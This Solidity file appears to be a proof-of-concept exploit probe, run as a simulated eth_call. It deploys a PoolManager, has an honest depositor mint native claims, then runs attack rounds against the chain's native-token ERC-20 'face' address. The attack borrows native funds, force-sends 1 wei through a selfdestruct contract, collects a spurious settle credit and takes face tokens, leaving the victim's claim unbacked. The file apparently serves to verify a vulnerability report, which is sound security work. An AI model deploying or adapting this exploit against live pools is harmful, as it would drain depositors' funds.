// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

// Read-only probe for eth_call (creation call, no `to`) on Arc. Its constructor deploys THIS
// checkout's PoolManager inside the simulated call, lets an honest depositor mint native claims,
// runs one negative-control round and two attack rounds against Arc's real native face
// 0x3600..0000, and returns the numbers as the "runtime code" of the creation call.

import {PoolManager} from "../src/PoolManager.sol";
import {IPoolManager} from "../src/interfaces/IPoolManager.sol";
import {IUnlockCallback} from "../src/interfaces/callback/IUnlockCallback.sol";
import {Currency} from "../src/types/Currency.sol";

interface IFace {
    function balanceOf(address) external view returns (uint256);
    function decimals() external view returns (uint8);
}

contract PushOnce {
    constructor(address to) payable {
        selfdestruct(payable(to));
    }
}

contract ProbeDepositor is IUnlockCallback {
    IPoolManager immutable pm;

    constructor(IPoolManager _pm) payable {
        pm = _pm;
    }

    receive() external payable {}

    function deposit(uint256 amt) external {
        pm.unlock(abi.encode(uint8(0), amt));
    }

    function withdraw(uint256 amt) external {
        pm.unlock(abi.encode(uint8(1), amt));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (uint8 op, uint256 amt) = abi.decode(data, (uint8, uint256));
        if (op == 0) {
            pm.sync(Currency.wrap(address(0)));
            pm.settle{value: amt}();
            pm.mint(address(this), 0, amt);
        } else {
            pm.burn(address(this), 0, amt);
            pm.take(Currency.wrap(address(0)), address(this), amt);
        }
        return "";
    }
}

contract ProbeAttacker is IUnlockCallback {
    IPoolManager immutable pm;
    Currency immutable face;
    Currency constant NATIVE = Currency.wrap(address(0));
    uint256 public lastCredit;
    uint256 public gasPerRound;

    constructor(IPoolManager _pm, Currency _face) payable {
        pm = _pm;
        face = _face;
    }

    receive() external payable {}

    function attack(uint256 rounds, int256 adj) external {
        pm.unlock(abi.encode(rounds, adj));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (uint256 rounds, int256 adj) = abi.decode(data, (uint256, int256));
        for (uint256 i; i < rounds; ++i) {
            uint256 g0 = gasleft();
            uint256 r = address(pm).balance % 1e12;
            uint256 t = uint256(int256(r + 1) + adj);
            pm.take(NATIVE, address(this), t);
            pm.sync(face);
            new PushOnce{value: 1}(address(pm));
            uint256 credit = pm.settle();
            lastCredit = credit;
            if (credit > 0) pm.take(face, address(this), credit);
            pm.sync(NATIVE);
            pm.settle{value: t}();
            gasPerRound = g0 - gasleft();
        }
        return "";
    }
}

contract ArcRunner {
    receive() external payable {}

    function run() external payable returns (uint256[16] memory o) {
        address faceAddr = 0x3600000000000000000000000000000000000000;
        IFace f = IFace(faceAddr);
        PoolManager pm = new PoolManager(address(this));
        uint256 D = 5e12 + 7;
        ProbeDepositor victim = new ProbeDepositor{value: D}(IPoolManager(address(pm)));
        victim.deposit(D);
        ProbeAttacker atk = new ProbeAttacker{value: 1e18}(IPoolManager(address(pm)), Currency.wrap(faceAddr));

        o[0] = f.decimals();
        o[1] = address(pm).balance;
        o[2] = f.balanceOf(address(pm));
        o[3] = address(atk).balance;
        // negative control: borrow one wei less, boundary not crossed
        atk.attack(1, -1);
        o[4] = atk.lastCredit();
        o[5] = address(pm).balance;
        o[6] = address(atk).balance;
        // claimed sequence, two rounds
        atk.attack(2, 0);
        o[7] = atk.lastCredit();
        o[8] = atk.gasPerRound();
        o[9] = address(pm).balance;
        o[10] = address(atk).balance;
        o[11] = f.balanceOf(address(pm));
        // honest depositor tries to withdraw its whole claim
        try victim.withdraw(D) {
            o[12] = 1;
        } catch {
            o[12] = 0;
        }
        // and what it can still withdraw
        uint256 avail = address(pm).balance;
        try victim.withdraw(avail) {
            o[13] = 1;
        } catch {
            o[13] = 0;
        }
        o[14] = pm.balanceOf(address(victim), 0); // claim left that has no backing
        o[15] = address(pm).balance;
    }
}
